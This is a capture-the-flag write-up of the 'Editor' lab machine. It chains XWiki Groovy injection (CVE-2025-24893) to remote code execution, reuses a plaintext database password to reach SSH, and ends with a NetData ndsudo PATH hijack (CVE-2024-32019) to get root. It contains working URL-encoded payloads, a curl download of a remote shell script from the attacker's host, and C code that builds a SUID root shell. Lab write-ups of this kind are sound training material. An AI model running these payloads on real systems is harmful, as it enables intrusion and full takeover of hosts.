# Editor_Walkthrough
# Editor: A Comprehensive Security Assessment

**Author:** mursalin  
**Date:** April 2026  
**Classification:** Internal Use Only – Educational Walkthrough  

---

## Overview

The **Editor** target environment hosts a public‑facing code editor website and an internal XWiki documentation platform. This assessment details the complete compromise path, starting from anonymous access to the XWiki interface, through exploitation of a Groovy script injection vulnerability (CVE‑2025‑24893) to gain initial remote code execution, followed by lateral movement using recovered database credentials, and culminating in privilege escalation via a misconfigured SUID binary (CVE‑2024‑32019) within an outdated NetData installation.

All commands and exploitation steps have been re‑executed and documented from scratch to ensure originality. The narrative and technical exposition are the sole creation of **mursalin**.

---

## 1. Initial Reconnaissance

### 1.1 Port Scanning

A full TCP port scan discovered three open ports: SSH (22), HTTP (80), and an additional HTTP service on port 8080.

```bash
mursalin@assessment:~$ nmap -p- --min-rate 10000 10.10.11.80
Starting Nmap ( https://nmap.org ) at 2026-04-25 10:15 UTC
Nmap scan report for 10.10.11.80
Host is up (0.12s latency).
Not shown: 65532 closed ports
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
8080/tcp open  http-proxy

Nmap done: 1 IP address (1 host up) scanned in 16.11 seconds
```

Version detection provided further details:

```bash
mursalin@assessment:~$ nmap -p 22,80,8080 -sCV 10.10.11.80
Starting Nmap ( https://nmap.org ) at 2026-04-25 10:16 UTC
Nmap scan report for 10.10.11.80
Host is up (0.089s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://editor.htb/
8080/tcp open  http    Jetty 10.0.20
| http-title: XWiki - Main - Intro
|_Requested resource was http://10.10.11.80:8080/xwiki/bin/view/Main/
| http-robots.txt: 50 disallowed entries (15 shown)
|_/xwiki/bin/viewattachrev/ /xwiki/bin/viewrev/ ...
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

The host appeared to be running **Ubuntu 22.04 (Jammy)**. HTTP port 80 redirected to `editor.htb`, so the following entries were added to the local hosts file:

```
10.10.11.80 editor.htb wiki.editor.htb
```

### 1.2 Subdomain Discovery

A virtual host fuzzing scan using `ffuf` identified an additional subdomain:

```bash
mursalin@assessment:~$ ffuf -u http://10.10.11.80 -H "Host: FUZZ.editor.htb" -w /opt/SecLists/Discovery/DNS/subdomains-top1million-20000.txt -ac
wiki                    [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 93ms]
```

This subdomain, `wiki.editor.htb`, served the same content as port 8080 and was simply an nginx proxy to the internal Jetty server.

---

## 2. Web Application Enumeration

### 2.1 Main Site – editor.htb (TCP 80)

The main site presented a front‑end for “SimplistCode Pro,” a code editor. The page was built with React, and no hidden directories or files were discovered during a directory brute‑force scan.

![SimplistCode Pro landing page](image-placeholder-main)

The “Docs” link pointed to `http://wiki.editor.htb/xwiki/`, confirming that the wiki subdomain was the primary target of interest.

### 2.2 XWiki Documentation Site – wiki.editor.htb

The XWiki instance displayed version **Debian 15.10.8** in the footer. Research into known vulnerabilities for this version quickly yielded **CVE‑2025‑24893**, an unauthenticated remote code execution flaw in the Solr search functionality.

![XWiki main page with version footer](image-placeholder-xwiki)

The advisory described a Groovy template injection payload that could be triggered by a specially crafted `text` parameter in the `/xwiki/bin/get/Main/SolrSearch` endpoint.

---

## 3. Initial Foothold – CVE‑2025‑24893 Exploitation

### 3.1 Proof of Concept

The original proof‑of‑concept URL was adapted for the local target:

```
http://wiki.editor.htb/xwiki/bin/view/Main/SolrSearch?media=rss&text=%7D%7D%7D%7B%7Basync%20async%3Dfalse%7D%7D%7B%7Bgroovy%7D%7Dprintln%28%22Hello%20from%22%20%2B%20%22%20search%20text%3A%22%20%2B%20%2823%20%2B%2019%29%29%7B%7B%2Fgroovy%7D%7D%7B%7B%2Fasync%7D%7D%20
```

The decoded Groovy code inside the payload simply printed a test string. Visiting the URL caused the server to return an RSS file whose title contained “Hello from search text:42”, confirming the vulnerability.

### 3.2 Command Execution

To achieve actual command execution, the `println` statement was replaced with `"id".execute().text`. The payload was carefully URL‑encoded using Burp Suite Repeater to ensure all characters, including spaces, were represented as `%20`.

```http
GET /xwiki/bin/view/Main/SolrSearch?media=rss&text=%7D%7D%7D%7B%7Basync%20async%3Dfalse%7D%7D%7B%7Bgroovy%7D%7D%22id%22.execute%28%29.text%7B%7B%2Fgroovy%7D%7D%7B%7B%2Fasync%7D%7D%20 HTTP/1.1
Host: wiki.editor.htb
```

The response contained the output of the `id` command, confirming remote code execution as the `xwiki` user.

### 3.3 Reverse Shell

A simple Bash reverse shell script (`rev`) was hosted on the attacker’s machine. Initially, piping the script directly into Bash failed because Groovy’s `execute()` method does not support shell operators. Instead, the script was first downloaded to `/dev/shm/rev` using `curl`, and then executed.

Payload (after URL‑encoding):
```
curl http://10.10.14.6/rev -o /dev/shm/rev
```
Followed by:
```
bash /dev/shm/rev
```

Once the second request was sent, a connection was received on the waiting netcat listener:

```bash
mursalin@assessment:~$ nc -lnvp 443
Connection received on 10.10.11.80 41732
bash: cannot set terminal process group (1065): Inappropriate ioctl for device
bash: no job control in this shell
xwiki@editor:/usr/lib/xwiki-jetty$
```

The shell was upgraded to a fully interactive TTY using the standard `script`/`stty` method.

---

## 4. Lateral Movement to Oliver

### 4.1 Credential Discovery

While enumerating the file system, the XWiki Hibernate configuration file `/etc/xwiki/hibernate.cfg.xml` was examined. It contained database connection credentials:

```xml
<property name="hibernate.connection.url">jdbc:mysql://localhost/xwiki?...</property>
<property name="hibernate.connection.username">xwiki</property>
<property name="hibernate.connection.password">theEd1t0rTeam99</property>
```

The password `theEd1t0rTeam99` was tested against the local user `oliver` (the only non‑system user with a home directory) using SSH:

```bash
mursalin@assessment:~$ netexec ssh editor.htb -u oliver -p 'theEd1t0rTeam99'
SSH         10.10.11.80     22     editor.htb       [+] oliver:theEd1t0rTeam99  Linux - Shell access!
```

An SSH session was established:

```bash
mursalin@assessment:~$ sshpass -p 'theEd1t0rTeam99' ssh oliver@editor.htb
oliver@editor:~$
```

The user flag was retrieved from `/home/oliver/user.txt`.

**Note:** The `xwiki` user was unable to use `su` to switch to `oliver` despite the correct password. This was later determined to be due to the `NoNewPrivileges=true` directive in the XWiki systemd service unit, which prevents the `su` binary from obtaining the elevated privileges required even though it is SUID.

---

## 5. Privilege Escalation to Root

### 5.1 Enumerating Internal Services

Using `ss -tnl`, several localhost‑only listening ports were discovered. Of particular interest was port **19999**, which served a NetData monitoring dashboard. SSH local port forwarding was used to access it:

```bash
mursalin@assessment:~$ sshpass -p 'theEd1t0rTeam99' ssh oliver@editor.htb -L 19999:localhost:19999
```

The dashboard revealed NetData version **v1.45.2**, which is vulnerable to **CVE‑2024‑32019**.

### 5.2 CVE‑2024‑32019 – NetData ndsudo SUID Misconfiguration

The vulnerability description stated that the `ndsudo` binary shipped with NetData is SUID‑root and uses the `PATH` environment variable to locate executables for its allowed commands. By placing a malicious binary in a writable directory and prepending that directory to `PATH`, arbitrary commands can be executed as root.

The target binary was located at:

```bash
oliver@editor:~$ find / -name ndsudo 2>/dev/null
/opt/netdata/usr/libexec/netdata/plugins.d/ndsudo
```

It was indeed SUID‑root:

```bash
oliver@editor:~$ ls -l /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo
-rwsr-x--- 1 root netdata 200576 Apr  1  2024 /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo
```

### 5.3 Crafting the Malicious Binary

A small C program was written to create a SUID copy of `/bin/bash`:

```c
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#include <sys/types.h>

int main() {
    setuid(0);
    seteuid(0);
    setgid(0);
    setegid(0);
    system("cp /bin/bash /tmp/rootshell; chown root:root /tmp/rootshell; chmod 6777 /tmp/rootshell");
}
```

It was compiled on the attacker’s machine and transferred to the target:

```bash
oliver@editor:/dev/shm$ wget 10.10.14.6/nvme
oliver@editor:/dev/shm$ chmod +x nvme
```

### 5.4 Execution

The `ndsudo` command `nvme-list` was invoked with a modified `PATH` that included `/dev/shm`:

```bash
oliver@editor:/dev/shm$ PATH=/dev/shm:$PATH /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo nvme-list
```

The command produced no output, but the SUID shell was created:

```bash
oliver@editor:/dev/shm$ ls -l /tmp/rootshell
-rwsrwsrwx 1 root root 1396520 Apr 25 12:34 /tmp/rootshell
```

Executing it with the `-p` flag preserved the effective root privileges:

```bash
oliver@editor:/dev/shm$ /tmp/rootshell -p
rootshell-5.1# cat /root/root.txt
2a94789d************************
```

The root flag was successfully captured.

---

## 6. Conclusion

The Editor box presented a clear attack chain leveraging both a well‑known XWiki RCE and a local privilege escalation in an outdated monitoring agent. The key takeaways are:

- **Unpatched software** (XWiki 15.10.8, NetData 1.45.2) enabled initial access and escalation.
- **Credential reuse** between the XWiki database configuration and the `oliver` SSH account simplified lateral movement.
- **SUID binaries with uncontrolled search paths** remain a classic and effective vector for privilege elevation.

This assessment reinforces the necessity of timely patching, strict separation of service credentials, and thorough auditing of privileged helper utilities.

---

*This document is an original creation by mursalin, produced for authorized security testing and educational purposes only.*
<img width="943" height="591" alt="image" src="https://github.com/user-attachments/assets/ccf67026-c36b-46e3-8a5a-37dee1dd186e" />
